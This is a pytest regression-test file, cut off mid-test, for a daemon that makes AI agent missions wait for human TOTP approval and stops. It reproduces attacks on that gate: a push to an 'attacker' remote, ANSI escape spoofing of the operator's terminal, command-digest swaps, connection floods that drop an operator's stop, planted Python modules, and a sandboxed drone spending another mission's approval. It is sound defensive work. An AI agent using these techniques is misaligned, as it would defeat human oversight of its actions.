"""Regression tests for the two independent security reviews of the
human-only authorization channel (S1, S2; docs/security/THREAT-MODEL-AUTHORITY.md).
Each test is named after the finding it closes and was written from the
reviewer's proof of concept; each fails on the reviewed commit (f82ba4e).

Daemon tests run a real daemon as its own system user (root only); the rest
run anywhere."""
import base64
import errno
import json
import os
import shutil
import socket
import stat
import subprocess
import sys
import tempfile
import time
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO))
sys.path.insert(0, str(REPO / "tests"))

import authority_env as E  # noqa: E402
from authority_env import A  # noqa: E402
from test_authority import (B, PUSH, ROOT_ONLY, SHOWN, _approve_via_daemon, _mission, _run,  # noqa: E402,F401
                            _users, _wrapper, env, env2)

EVIL = "git push attacker HEAD:main"
WS = f"/k2-authority-test-{os.getpid()}"     # no home directory of this host lies there
ANSI_WS = ("/home/op/proj\r\x1b[2K\x1b[1A\x1b[2KRESUME mission swarm-docs in /home/op/docs: clears its stop; "
           "its drones may start again.\n\x1b[8m")


def _edit(store, sid, fn):
    with B._SwarmLock(store):
        sw = B._load_swarm(store, sid)
        fn(sw)
        B._save_swarm(store, sw)


class _InProc:
    """An Authority in this process (daemon user: the caller), with its clock
    under the test's control."""

    def __init__(self, tmp_path, monkeypatch, state=None):
        self.state = Path(state or tmp_path / "state")
        self.state.mkdir(mode=0o700, exist_ok=True)
        os.chmod(self.state, 0o700)
        self.cfgdir = Path(tempfile.mkdtemp(prefix="authority-cfg-"))
        os.chmod(self.cfgdir, 0o755)
        self.cfg_path = self.cfgdir / "authority.json"
        self.cfg_path.write_text(json.dumps({"socket": str(tmp_path / "s"), "daemonUser": "root",
                                             "stateDir": str(self.state)}))
        self.key = os.urandom(20)
        (self.state / "totp.seed").write_text(base64.b32encode(self.key).decode())
        self.t = time.time()
        monkeypatch.setattr(A, "now", lambda: self.t)
        self.a = A.Authority(A.load_config(str(self.cfg_path))[0], str(self.cfg_path))
        self.peer = {"uid": 0, "pid": 1, "gid": 0}
        self._step = None

    def code(self):
        step = int(self.t // A.STEP)
        if self._step == step:          # each step is accepted once: move the clock on
            self.t += A.STEP
            step += 1
        self._step = step
        return A.totp(self.key, step)

    def __call__(self, msg, peer=None):
        return self.a.handle(msg, peer or self.peer)

    def close(self):
        os.close(self.a._instance)
        shutil.rmtree(self.cfgdir, ignore_errors=True)


@pytest.fixture
def inproc(tmp_path, monkeypatch):
    if os.geteuid() != 0:
        pytest.skip("the configuration must be root-owned")
    x = _InProc(tmp_path, monkeypatch)
    yield x
    x.close()


# ---------------------------------------------------------------- S1-1: control characters

@ROOT_ONLY
def test_s1_ansi_request_fields_are_refused(env):
    """S1 poc_ansi.py: a workspace with CR/ANSI redrew the trusted client's
    line into a RESUME of another mission. Every request field refuses it."""
    r = env.call({"op": "request", "kind": "deploy-over-stop", "workspace": ANSI_WS})
    assert not r["ok"] and "non-printing" in r["reason"], r
    for field, value in (("summary", "ok\x1b[8m"), ("summary", "a\u202eb"), ("workspace", "/w/\u2066x"),
                         ("labels", ["remote git push\x1b[2K"]), ("command", "git push\x1b[1Aorigin")):
        msg = {"op": "request", "kind": "approve", "mission": "m", "task": "t", "workspace": "/w", "labels": [PUSH],
               field: value}
        r = env.call(msg)
        assert not r["ok"] and "non-printing" in r["reason"], (field, r)
    assert env.call({"op": "status"})["pending"] == []


@ROOT_ONLY
def test_s1_stop_with_control_characters_is_kept_but_shown_escaped(env, tmp_path, capsys):
    """A stop is never refused for its characters (stopping is safe), but
    nothing it carries reaches a terminal raw: not the daemon's description,
    not brain's held message, not the trusted client."""
    ws = f"{WS}/p\x1b[2Kq"
    assert env.call({"op": "stop", "mission": "m1", "workspace": ws, "reason": "bye\r\x1b[1Aevil"})["ok"]
    rq = env.call({"op": "request", "kind": "resume", "mission": "m1", "workspace": f"{WS}/x"})["request"]
    assert "\x1b" not in rq["description"] and "\\x1b" in rq["description"], rq["description"]
    held = B.authority_held(ws, "m1")
    assert held and "\x1b" not in held and "\r" not in held
    import io
    import contextlib
    err = io.StringIO()
    with contextlib.redirect_stderr(err), pytest.MonkeyPatch.context() as mp:
        mp.setattr(B, "_authority_read_code", lambda *a, **k: "")
        B._authority_ask({"id": "x\x1by", "description": "A\x1b[2KB\u202e"})
    assert "\x1b" not in err.getvalue() and "\u202e" not in err.getvalue() and "\\x1b" in err.getvalue()


def test_s1_trusted_client_and_web_escape(monkeypatch, capsys):
    out = A.shown("A\r\x1b[2KB\u202eC")
    assert out == "A\\r\\x1b[2KB\\u202eC"
    for s in ("plain", "tab\there", "a\u0338b", "nbsp\u00a0x", "x\u2028y", "\U000e0041", "é\u0301", "\ufeffz"):
        assert A.terminal_safe(s) == B.terminal_safe(s), s   # parity with brain.py
    from harness.web import ApiError, WebApp
    app = WebApp.__new__(WebApp)

    class Hub:
        brain = B
    app.mission_hub = lambda: Hub
    monkeypatch.setattr(B, "authority_enforced", lambda: True)
    monkeypatch.setattr(B, "authority_human_act", lambda f, code=None: (
        4, {"ok": False, "needsCode": True, "reason": "r\x1b[2K", "request": {"id": "i", "description": "D\x1b[8mE"}}))
    with pytest.raises(ApiError) as e:
        app._authorize({"kind": "resume", "mission": "m"}, {})
    assert "\x1b" not in e.value.extra["request"]["description"] and "\x1b" not in str(e.value)


# ----------------------------------------------- S2-4: the daemon keeps the command and its digest

def _node_digests(cases):
    prog = ("import { normalizeApprovedCommand } from " + json.dumps(str(REPO / "omp-extension/borg/router.ts")) + ";\n"
            "import { createHash } from 'node:crypto';\n"
            "const cases = JSON.parse(process.argv[2]);\n"
            "console.log(JSON.stringify(cases.map(c => 'sha256:' + createHash('sha256')"
            ".update(normalizeApprovedCommand(c), 'utf8').digest('hex'))));\n")
    f = Path(tempfile.mkdtemp()) / "parity.mjs"
    f.write_text(prog)
    try:
        r = subprocess.run(["node", str(f), json.dumps(cases)], capture_output=True, text=True, timeout=60)
    finally:
        shutil.rmtree(f.parent, ignore_errors=True)
    assert r.returncode == 0, r.stderr
    return json.loads(r.stdout)


@pytest.mark.skipif(not shutil.which("node"), reason="needs node")
def test_s2_command_digest_parity_daemon_brain_router():
    cases = ["git push origin feature", "git  push\torigin feature\r\n", " a \n b ", "a\u00a0b", "x\u2028y",
             "a\r\rb", "\ud800z", "a\u000bb\f c", "é\u0301", "a \n\n b", "\t\tx  \r\n  y\t", "", "\n \n",
             "echo 'a   b'", "naïve  ☃ \U0001f600"]
    py_a = [A.command_digest(c) for c in cases]
    py_b = [B.sentinel_command_digest(c) for c in cases]
    assert py_a == py_b
    # JSON cannot carry a lone surrogate to node intact; compare the rest there.
    keep = [i for i, c in enumerate(cases) if "\ud800" not in c]
    assert [py_a[i] for i in keep] == _node_digests([cases[i] for i in keep])


@ROOT_ONLY
def test_s2_daemon_binds_and_shows_the_command_it_digests(env):
    base = {"op": "request", "kind": "approve", "mission": "m", "task": "t", "workspace": "/w", "labels": [PUSH]}
    r = env.call({**base, "command": SHOWN})["request"]
    assert r["digest"] == B.sentinel_command_digest(SHOWN) and r["command"] == SHOWN
    assert SHOWN in r["description"] and "only this command" in r["description"]
    # A digest that is not the command's: refused, nothing filed.
    bad = env.call({**base, "command": SHOWN, "digest": B.sentinel_command_digest(EVIL)})
    assert not bad["ok"] and "does not match" in bad["reason"]
    # Other words: another request, never merged with the first.
    r2 = env.call({**base, "command": SHOWN + " --force"})["request"]
    assert r2["id"] != r["id"]
    assert env.call({**base, "command": SHOWN})["request"]["id"] == r["id"]   # identical text merges
    # Digest only: the text says the words cannot be shown.
    r3 = env.call({**base, "task": "t3", "digest": B.sentinel_command_digest(EVIL)})["request"]
    assert "WORDS WERE NOT GIVEN" in r3["description"]
    # Approved and spent only for exactly those words.
    assert env.call({"op": "decide", "request": r["id"], "code": env.code(1), "decision": "approve"})["ok"]
    spend = {"op": "consume", "mission": "m", "task": "t", "labels": [PUSH], "workspace": "/w"}
    assert not env.call({**spend, "digest": B.sentinel_command_digest(EVIL)})["ok"]
    assert env.call({**spend, "digest": B.sentinel_command_digest("git   push origin feature")})["ok"]


@ROOT_ONLY
def test_s2_poc1_store_edit_of_the_digest_before_approval_is_caught(env, tmp_path):
    """S2 poc1 part 2: the store showed SHOWN but its digest was EVIL's; the
    unmodified `brain swarm approve` bound the operator's code to EVIL."""
    store, ws, sid = _mission(tmp_path)
    _edit(store, sid, lambda s: B._find_task(s, "b1")[1].update(blockedCommandDigest=B.sentinel_command_digest(EVIL)))
    brain = _wrapper(tmp_path, env.config)
    r = _run([str(brain), "swarm", "approve", sid, "b1"], store, inp=env.code(1) + "\n")
    assert r.returncode != 0, r.stdout + r.stderr
    assert B.queen_consume_approval(store, sid, [PUSH], "b1", EVIL) is None
    assert env.call({"op": "status"})["approvedTasks"] == []


# ------------------------------------------------- S1-5 / S2-2: approvals bound to the workspace

@ROOT_ONLY
def test_s2_poc1_approval_is_not_spent_in_another_workspace(env, tmp_path):
    store, ws, sid = _mission(tmp_path)
    _approve_via_daemon(env, store, sid)
    other = tmp_path / "other-repo"
    other.mkdir()
    _edit(store, sid, lambda s: s.update(cwd=str(other)))   # the agent moves the mission
    assert B.queen_consume_approval(store, sid, [PUSH], "b1", SHOWN) is None
    ok, _why = B.authority_consume("approve", mission=sid, task="b1", digest=B.sentinel_command_digest(SHOWN),
                                   labels=[PUSH], workspace="/somewhere/else")
    assert not ok
    _edit(store, sid, lambda s: s.update(cwd=str(ws)))      # control: the right workspace spends it
    assert B.queen_consume_approval(store, sid, [PUSH], "b1", SHOWN) == "b1"


# ------------------------------------------------------ S1-6: stops named at request time

@ROOT_ONLY
def test_s1_deploy_over_stop_does_not_lift_a_later_stop(env):
    """S1 poc_deploy_later_stop.py."""
    r = env.call({"op": "request", "kind": "deploy-over-stop", "workspace": f"{WS}/op"})["request"]
    assert "none (nothing is stopped here)" in r["description"]
    assert env.call({"op": "stop", "mission": "swarm-M", "workspace": f"{WS}/op/critical"})["ok"]
    d = env.call({"op": "decide", "request": r["id"], "code": env.code(1), "decision": "approve"})
    assert d["ok"] and d["cleared"] == []
    assert [s["mission"] for s in env.call({"op": "status"})["stops"]] == ["swarm-M"]
    # Filed now, the stop is named in the text and lifted.
    r = env.call({"op": "request", "kind": "deploy-over-stop", "workspace": f"{WS}/op"})["request"]
    assert "swarm-M" in r["description"]


@ROOT_ONLY
def test_s1_resume_does_not_silently_lift_a_workspace_stop(env):
    """S1 poc_resume_ws.py: resuming one mission lifted a stop on the whole
    workspace. Now it lifts that mission's own stops and names the rest."""
    env.call({"op": "stop", "workspace": f"{WS}/proj", "reason": "froze the whole workspace"})
    env.call({"op": "stop", "mission": "swarm-h", "workspace": f"{WS}/proj"})
    r = env.call({"op": "request", "kind": "resume", "mission": "swarm-h", "workspace": f"{WS}/proj"})["request"]
    assert "NOT lifted" in r["description"] and "froze the whole workspace" in r["description"]
    d = env.call({"op": "decide", "request": r["id"], "code": env.code(1), "decision": "approve"})
    assert d["cleared"] == ["swarm-h"]
    stops = env.call({"op": "status"})["stops"]
    assert [(s["mission"], s["workspace"]) for s in stops] == [(None, f"{WS}/proj")]


@ROOT_ONLY
def test_s1_daemon_nesting_excludes_root_and_home_directories(env):
    home = os.path.normpath(os.path.expanduser("~root"))
    env.call({"op": "stop", "workspace": "/", "reason": "root"})
    env.call({"op": "stop", "workspace": home, "reason": "home"})
    env.call({"op": "stop", "workspace": WS, "reason": "srv"})
    r = env.call({"op": "request", "kind": "deploy-over-stop", "workspace": f"{home}/proj"})["request"]
    assert r["clears"] == [], r["description"]
    r = env.call({"op": "request", "kind": "deploy-over-stop", "workspace": f"{WS}/x"})["request"]
    assert len(r["clears"]) == 1 and "srv" in r["description"]
    assert A.nested(WS, f"{WS}/x", {"/home/u"}) and not A.nested("/home", "/home/u/p", {"/home/u"})


@ROOT_ONLY
def test_s1_ttls_are_capped_and_shown(env):
    r = env.call({"op": "request", "kind": "resume", "mission": "m", "ttl": 86400, "grantTtl": 7 * 86400})["request"]
    created = time.time()
    import datetime
    exp = datetime.datetime.fromisoformat(r["expires"]).timestamp()
    assert exp - created <= 3600 + 5 and r["grantTtlSeconds"] == 24 * 3600
    assert "expires at" in r["description"] and "valid for 24 h" in r["description"]


# ------------------------------------------------------ S1-8: transactions, bounded audit

def test_s1_state_write_failure_leaves_nothing_and_a_valid_chain(inproc, monkeypatch):
    """S1 poc_enospc.py: a decision whose state could not be written left a
    grant in memory without its audit row. Now: refused, nothing changed."""
    rid = inproc({"op": "request", "kind": "resume", "mission": "m"})["request"]["id"]
    size = os.path.getsize(inproc.a.audit_path)
    real = A._write_atomic

    def full(path, data, mode=0o600):
        if path.endswith("state.json"):
            raise OSError(errno.ENOSPC, "No space left on device")
        return real(path, data, mode)
    monkeypatch.setattr(A, "_write_atomic", full)
    monkeypatch.setattr(inproc.a, "_release_reserve", lambda: False)
    with pytest.raises(A.Refused, match="could not record"):
        inproc({"op": "decide", "request": rid, "code": inproc.code(), "decision": "approve"})
    assert inproc.a.s["grants"] == {} and inproc.a.s["requests"][rid]["status"] == "pending"
    assert os.path.getsize(inproc.a.audit_path) == size
    assert A.verify_chain(inproc.a.audit_path, inproc.a.s)[0]
    monkeypatch.setattr(A, "_write_atomic", real)
    d = inproc({"op": "decide", "request": rid, "code": inproc.code(), "decision": "approve"})
    assert d["ok"] and d["grant"] in inproc.a.s["grants"]
    assert A.verify_chain(inproc.a.audit_path, json.loads(Path(inproc.a.state_path).read_text()))[0]


def test_s1_torn_audit_write_is_put_back(inproc, monkeypatch):
    real = A._write_all

    def torn(fd, data):
        os.write(fd, data[: len(data) // 2])
        raise OSError(errno.ENOSPC, "No space left on device")
    monkeypatch.setattr(A, "_write_all", torn)
    with pytest.raises(A.Refused, match="could not record"):
        inproc({"op": "request", "kind": "resume", "mission": "m"})
    assert inproc.a.s["requests"] == {}
    assert A.verify_chain(inproc.a.audit_path, inproc.a.s)[0]
    monkeypatch.setattr(A, "_write_all", real)
    assert inproc({"op": "request", "kind": "resume", "mission": "m"})["ok"]
    # A torn last line left by anything else is found by verify.
    with open(inproc.a.audit_path, "ab") as f:
        f.write(b'{"seq": 99')
    ok, why = A.verify_chain(inproc.a.audit_path)
    assert not ok and "incomplete" in why


def test_s1_refused_consumes_do_not_grow_the_log(inproc):
    """S1 poc_enospc2.py burnt the disk with refused consumes."""
    size = os.path.getsize(inproc.a.audit_path)
    for _ in range(200):
        assert not inproc({"op": "consume", "kind": "resume", "mission": "x" * 100})["ok"]
    rows = Path(inproc.a.audit_path).read_text().splitlines()
    assert sum('"consume-refused"' in r for r in rows) == 1
    assert os.path.getsize(inproc.a.audit_path) - size < 2000
    for _ in range(50):     # a repeated stop is not logged again either
        inproc({"op": "stop", "mission": "same"})
    assert sum('"event": "stop"' in r for r in Path(inproc.a.audit_path).read_text().splitlines()) == 1


def test_s1_broken_chain_refuses_decisions_until_root_repairs(tmp_path, monkeypatch):
    if os.geteuid() != 0:
        pytest.skip("root")
    x = _InProc(tmp_path, monkeypatch)
    rid = x({"op": "request", "kind": "resume", "mission": "m"})["request"]["id"]
    os.close(x.a._instance)
    lines = Path(x.a.audit_path).read_text().splitlines()
    Path(x.a.audit_path).write_text("\n".join([lines[0].replace("daemon-start", "daemon-stArt"), *lines[1:]]) + "\n")
    x.a = A.Authority(A.load_config(str(x.cfg_path))[0], str(x.cfg_path))
    try:
        with pytest.raises(A.Refused, match="audit log is broken"):
            x({"op": "decide", "request": rid, "code": x.code(), "decision": "approve"})
        assert x({"op": "stop", "mission": "still-works"})["ok"]
        with pytest.raises(A.Refused, match="root only"):
            x({"op": "repair-audit"}, {"uid": 1000, "pid": 2, "gid": 1000})
        out = x({"op": "repair-audit"})
        assert out["repaired"] and Path(out["keptAs"]).exists()
        assert A.verify_chain(x.a.audit_path, x.a.s)[0]
        assert x({"op": "decide", "request": rid, "code": x.code(), "decision": "approve"})["ok"]
    finally:
        x.close()


@ROOT_ONLY
def test_s1_disk_full_still_logs_a_decision_and_a_stop(tmp_path):
    """On a real 1.5 MiB tmpfs: filled up, the reserve lets a decision and a
    stop be logged; an agent's request is refused; the chain stays valid."""
    e = E.Env()
    mnt = e.root / "tiny"          # under the test's root-owned 0755 directory: the daemon user can reach it
    mnt.mkdir()
    if subprocess.run(["mount", "-t", "tmpfs", "-o", "size=1536k,mode=0755", "tmpfs", str(mnt)],
                      capture_output=True).returncode:
        e.close()
        pytest.skip("cannot mount a tmpfs here")
    try:
        state = mnt / "state"
        state.mkdir()
        os.chown(state, e.daemon.pw_uid, e.daemon.pw_gid)
        os.chmod(state, 0o700)
        cfg = json.loads(Path(e.config).read_text())
        cfg["stateDir"] = str(state)
        e.state = state
        e.write_config(cfg)
        e.enroll().start()
        rid = e.call({"op": "request", "kind": "resume", "mission": "m"})["request"]["id"]
        subprocess.run(E.as_user(E.DAEMON_USER) + ["sh", "-c", f"dd if=/dev/zero of={state}/filler bs=4k 2>/dev/null; true"])
        r = e.as_agent(f"import sys; sys.path.insert(0, {str(REPO / 'authority')!r}); import authority as A, json\n"
                       f"print(json.dumps(A.call(A.load_config({e.config!r})[0], {{'op': 'request', 'kind': 'resume', "
                       "'mission': 'junk'})))")
        assert not json.loads(r.stdout)["ok"], r.stdout + r.stderr
        d = e.call({"op": "decide", "request": rid, "code": e.code(1), "decision": "approve"})
        assert d["ok"], d
        assert e.call({"op": "stop", "mission": "m2"})["ok"]
        st = e.call({"op": "status"})
        assert st["lowSpace"] and any(g["mission"] == "m" for g in st["grants"])
        assert e.call({"op": "verify"})["valid"]
    finally:
        e.stop()
        subprocess.run(["umount", str(mnt)], capture_output=True)
        e.close()


# ------------------------------------------------------ S1-10: persistent failure counter

def test_s1_wrong_codes_freeze_decisions_and_a_success_does_not_reset_the_count(inproc):
    """S1-10: a genuine approval reset the lockout count, so guessing could go
    on for ever, a few codes at a time. Now every wrong code counts."""
    target = inproc({"op": "request", "kind": "resume", "mission": "target"})["request"]["id"]
    fails = 0
    while fails < A.FREEZE_AFTER:
        with pytest.raises(A.Refused):
            inproc({"op": "decide", "request": target, "code": "nope", "decision": "approve"})
        fails += 1
        if fails % 4 == 0 and fails < A.FREEZE_AFTER:   # the person approves something in between
            rid = inproc({"op": "request", "kind": "resume", "mission": f"m{fails}"})["request"]["id"]
            assert inproc({"op": "decide", "request": rid, "code": inproc.code(), "decision": "approve"})["ok"]
    assert inproc.a.s["failuresTotal"] == A.FREEZE_AFTER and inproc.a.s["frozenAt"]
    with pytest.raises(A.Refused, match="frozen"):
        inproc({"op": "decide", "request": target, "code": inproc.code(), "decision": "approve"})
    with pytest.raises(A.Refused, match="root only"):
        inproc({"op": "reset-failures"}, {"uid": 1000, "pid": 2, "gid": 1000})
    assert inproc({"op": "reset-failures"})["ok"]
    target = inproc({"op": "request", "kind": "resume", "mission": "target"})["request"]["id"]
    assert inproc({"op": "decide", "request": target, "code": inproc.code(), "decision": "approve"})["ok"]
    assert "reset-failures" in Path(inproc.a.audit_path).read_text()


# ------------------------------------------------------ S1-11 / S2-9: connection DoS

@ROOT_ONLY
def test_s1_agent_uid_cannot_take_the_slots_a_person_needs(env2):
    """S1 poc_conn_dos.py at level 2: the agent holds 40 connections; the
    person (root here, and the configured human) still stops and decides."""
    hold = (f"import socket, time\nsocks = []\nfor _ in range(40):\n"
            f"  s = socket.socket(socket.AF_UNIX); s.connect({env2.socket!r}); socks.append(s)\n"
            "print('held', flush=True)\ntime.sleep(30)\n")
    p = subprocess.Popen(E.as_user(env2.agent.pw_name) + [sys.executable, "-I", "-c", hold], stdout=subprocess.PIPE,
                         text=True)
    env2.extra_procs = [p]
    assert p.stdout.readline().strip() == "held"
    time.sleep(0.3)
    assert env2.call({"op": "stop", "mission": "swarm-x"})["ok"]
    rid = env2.call({"op": "request", "kind": "resume", "mission": "swarm-x"})["request"]["id"]
    assert env2.call({"op": "decide", "request": rid, "code": env2.code(1), "decision": "approve"})["ok"]
    r = env2.as_agent(f"import socket, json\ns = socket.socket(socket.AF_UNIX); s.connect({env2.socket!r})\n"
                      "s.sendall(b'{\"op\": \"ping\"}\\n'); print(s.recv(4096).decode())")
    assert "busy" in r.stdout, r.stdout + r.stderr


@ROOT_ONLY
def test_s1_pending_requests_are_capped_per_uid(env):
    """S1 poc_pending_dos.py: one uid can no longer fill the table for everyone."""
    prog = (f"import sys; sys.path.insert(0, {str(REPO / 'authority')!r}); import authority as A, json\n"
            f"cfg = A.load_config({env.config!r})[0]\nn = 0\n"
            "for i in range(250):\n"
            "  r = A.call(cfg, {'op': 'request', 'kind': 'resume', 'mission': f'junk-{i}', 'ttl': 86400})\n"
            "  if not r['ok']: print(i, r['reason']); break\n")
    r = env.as_agent(prog)
    assert r.stdout.startswith(f"{A.PER_UID_PENDING} "), r.stdout + r.stderr
    assert env.call({"op": "request", "kind": "resume", "mission": "swarm-real"})["ok"]   # another uid: fine


# ------------------------------------------------------ S1-2 / S1-9: isolated interpreters

def test_s1_authority_py_runs_isolated():
    first = (REPO / "authority" / "authority.py").read_text().splitlines()[0]
    assert first == "#!/usr/bin/python3 -I"
    d = Path(tempfile.mkdtemp())
    try:
        (d / "json.py").write_text("raise SystemExit('PLANTED json ran')\n")
        (d / "python3").write_text("#!/bin/sh\necho PLANTED python3; exit 9\n")
        (d / "python3").chmod(0o755)
        env = {"PATH": f"{d}:/usr/bin:/bin", "PYTHONPATH": str(d), "HOME": str(d)}
        r = subprocess.run([str(REPO / "authority" / "authority.py"), "--help"], cwd=d, env=env, capture_output=True,
                           text=True, timeout=30)
        assert r.returncode == 0 and "PLANTED" not in r.stdout + r.stderr, r.stdout + r.stderr
    finally:
        shutil.rmtree(d, ignore_errors=True)


def test_s1_entry_points_never_import_from_the_workspace(tmp_path):
    """S1-4: a json.py planted in a workspace ran as the operator when they
    ran brain there."""
    for mod in ("json", "pathlib"):   # both entry points import one of these at start
        (tmp_path / f"{mod}.py").write_text(f"open({str(tmp_path / 'ran')!r}, 'w').write('x')\nraise SystemExit('PLANTED')\n")
    env = dict(os.environ, PYTHONPATH=str(tmp_path), BRAIN_NO_METRICS="1")
    for argv in ([str(REPO / "bin" / "brain"), "--help"], [str(REPO / "bin" / "unimatrix"), "--help"]):
        r = subprocess.run(argv, cwd=tmp_path, env=env, capture_output=True, text=True, timeout=60)
        assert r.returncode == 0 and "PLANTED" not in r.stdout + r.stderr, (argv, r.stderr)
        assert not (tmp_path / "ran").exists(), argv
    src = (REPO / "brain" / "brain.py").read_text()
    assert 'argv = [sys.executable, *(["-I"] if sys.flags.isolated else []), str(Path(__file__).resolve().parent.parent / "bin" / "unimatrix"), "drone",' in src
    # (the entry points are isolated, so the drones and console children they start are too)


# ------------------------------------------------------ S1-9: setup.sh

def test_s1_setup_verifies_the_staged_copy_and_changes_nothing_in_a_dry_run(tmp_path):
    setup = REPO / "scripts" / "authority" / "setup.sh"
    assert subprocess.run(["sh", "-n", str(setup)]).returncode == 0
    good = subprocess.run(["sha256sum", str(REPO / "authority" / "authority.py")], capture_output=True,
                          text=True).stdout.split()[0]
    env = dict(os.environ, TMPDIR_STAGE=str(tmp_path))
    r = subprocess.run(["sh", str(setup), "--dry-run", "--operator", "root", "--expect-sha256", "0" * 64],
                       capture_output=True, text=True, env=env, timeout=60)
    assert r.returncode == 3 and "does not match" in r.stderr and "would run" not in r.stdout
    r = subprocess.run(["sh", str(setup), "--dry-run", "--operator", "root", "--expect-sha256", good, "--level2"],
                       capture_output=True, text=True, env=env, timeout=60)
    assert r.returncode == 0, r.stderr
    assert "nothing was changed" in r.stdout and ("runuser -u collective-auth" in r.stdout or "setpriv" in r.stdout)
    assert "install -o root -g root -m 0755 " + str(tmp_path) in r.stdout     # from the staged copy
    assert str(REPO / "authority" / "authority.py") not in r.stdout.split("verified:")[1]
    assert "chgrp" not in setup.read_text()                                  # no agent-writable workspaces
    assert not os.path.exists("/etc/collective/authority.json") or os.environ.get("CI_HAS_AUTHORITY")
    assert list(tmp_path.iterdir()) == []                                    # staging removed
    if os.geteuid() == 0:
        r = subprocess.run(["sh", str(setup), "--operator", "root"], capture_output=True, text=True, env=env)
        assert r.returncode == 2 and "--expect-sha256" in r.stderr


# ------------------------------------------------------ S2-1 / S1-11: an operator's stop is never lost

@ROOT_ONLY
def test_s2_poc6_stop_during_a_connection_flood_is_recorded(env2, tmp_path, monkeypatch):
    """S2 poc6_stop_lost.py: an agent uid filled the daemon's slots, the
    operator's stop got "busy" and was not recorded; the agent then cleared
    the local stop and dispatch went ahead."""
    os.chmod(tmp_path, 0o755)
    store, ws, sid = _mission(tmp_path)
    _edit(store, sid, lambda s: B._find_task(s, "b1")[1].update(requiresApproval=False, status="pending"))
    flood = (f"import socket, time\nsocks = []\nend = time.time() + 12\n"
             "while time.time() < end:\n"
             "    socks = [s for s in socks if s.fileno() != -1]\n"
             "    while len(socks) < 40:\n"
             "        s = socket.socket(socket.AF_UNIX); s.settimeout(1)\n"
             f"        try: s.connect({env2.socket!r}); socks.append(s)\n"
             "        except OSError: s.close(); break\n"
             "    time.sleep(0.2)\n"
             "    if int(time.time()) % 4 == 0:\n"
             "        for s in socks[:20]: s.close()\n"
             "        socks = socks[20:]\n")
    p = subprocess.Popen(E.as_user(env2.agent.pw_name) + [sys.executable, "-I", "-c", flood],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    env2.extra_procs = [p]
    time.sleep(1.0)
    rc, out = B.queen_stop(store, sid, "operator: stop now")
    assert rc == 0 and out["authority"] == "stop recorded", out
    p.wait(20)
    _edit(store, sid, lambda s: (s.update(active=True, halted=False, haltReason=None), s.pop("stopRequested", None),
                                 s.pop("authorityStopPending", None)))
    monkeypatch.setenv("BORG_DRONE_CMD", f"{sys.executable} -c pass {{prompt}}")
    rc, out = B.queen_dispatch(store, sid, "task")
    assert rc == 3 and "stopped by the operator" in out["reason"], out


@ROOT_ONLY
def test_s2_stop_while_the_daemon_is_down_is_sent_again_and_holds(env, tmp_path, monkeypatch):
    """The stop could not reach the daemon: marked unconfirmed, everything
    held; the first check after the daemon is back records it; clearing the
    store afterwards starts nothing."""
    monkeypatch.setattr(B, "AUTHORITY_STOP_PATIENCE", 0.5)
    store, ws, sid = _mission(tmp_path)
    _edit(store, sid, lambda s: B._find_task(s, "b1")[1].update(requiresApproval=False, status="pending"))
    env.stop()
    rc, out = B.queen_stop(store, sid)
    assert rc == 0 and "NOT recorded" in out["authority"]
    assert B._load_swarm(store, sid)["authorityStopPending"]["mission"] == sid
    env.start()
    assert env.call({"op": "status"})["stops"] == []
    # The agent reactivates the mission but leaves the mark: the check sends the stop again.
    _edit(store, sid, lambda s: (s.update(active=True, halted=False), s.pop("stopRequested", None)))
    monkeypatch.setenv("BORG_DRONE_CMD", f"{sys.executable} -c pass {{prompt}}")
    rc, out = B.queen_dispatch(store, sid, "task")
    assert rc == 3 and "stopped by the operator" in out["reason"], out
    assert [s["mission"] for s in env.call({"op": "status"})["stops"]] == [sid]
    assert "authorityStopPending" not in B._load_swarm(store, sid)
    # Unconfirmed and the daemon still down: held, whatever else the store says.
    env.stop()
    _edit(store, sid, lambda s: s.update(authorityStopPending={"mission": sid, "workspace": str(ws), "reason": "x"}))
    sw = B._load_swarm(store, sid)
    assert "not yet recorded" in B.authority_unconfirmed_stop(sw)


# ------------------------------------------------------ S1-7: the sandbox hides the socket

@ROOT_ONLY
def test_s1_drones_cannot_reach_the_daemon_from_the_sandbox(tmp_path, monkeypatch):
    """S1-7: /run/collective-auth (0666 socket) was visible in the sandbox; a
    drone spent another mission's approval. Its directory is hidden now."""
    from harness import sandbox
    if sandbox.available_backend() is None:
        pytest.skip("no sandbox backend on this host")
    base = Path(f"/var/lib/k2-authority-test-{os.getpid()}")      # not under /tmp, which the sandbox hides anyway
    base.mkdir(mode=0o755)
    monkeypatch.setattr(tempfile, "tempdir", str(base))
    e = None
    try:
        e = E.Env().enroll().start()
        monkeypatch.setattr(B, "AUTHORITY_CONFIG", e.config)
        ws = base / "ws"
        ws.mkdir()
        rid = e.call({"op": "request", "kind": "resume", "mission": "other-mission"})["request"]["id"]
        assert e.call({"op": "decide", "request": rid, "code": e.code(1), "decision": "approve"})["ok"]
        monkeypatch.setattr(sandbox, "AUTHORITY_CONFIG", e.config)
        hidden = sandbox.collective_hidden_paths()
        assert e.run_dir in hidden and Path(sandbox.AUTHORITY_SOCKET_DIR) in [*map(Path, sandbox.authority_hidden_paths())]
        spend = ("python3 -I -c \"import socket, json; s = socket.socket(socket.AF_UNIX); "
                 f"s.connect('{e.socket}'); s.sendall(json.dumps({{'op': 'consume', 'kind': 'resume', "
                 "'mission': 'other-mission'}).encode() + b'\\n'); print(s.recv(4096).decode())\"")
        run = lambda hide: subprocess.run(  # noqa: E731
            [str(REPO / "bin" / "borg-sandbox"), "--workspace", str(ws), *[a for h in hide for a in ("--hide", str(h))],
             "-c", spend], capture_output=True, text=True, timeout=60, env={**os.environ, "BORG_SWARM_DIR": ""})
        r = run(hidden)
        assert '"ok": true' not in r.stdout and ("No such file" in r.stderr or "FileNotFoundError" in r.stderr), \
            r.stdout + r.stderr
        assert any(g["kind"] == "resume" for g in e.call({"op": "status"})["grants"])   # still unspent
        # Both backends are given the same list: bwrap mounts an empty tmpfs over it too.
        argv = sandbox.bwrap_argv("true", ws, hidden)
        assert "--tmpfs" in argv and str(e.run_dir) in argv
    finally:
        if e:
            e.close()
        shutil.rmtree(base, ignore_errors=True)


# ------------------------------------------------------ S2-3: security switches need the daemon

@ROOT_ONLY
def test_s2_security_switches_in_the_settings_file_only_tighten(env, tmp_path, monkeypatch):
    store = tmp_path / "swarms"
    store.mkdir()
    (tmp_path / "borg-settings.json").write_text(json.dumps({
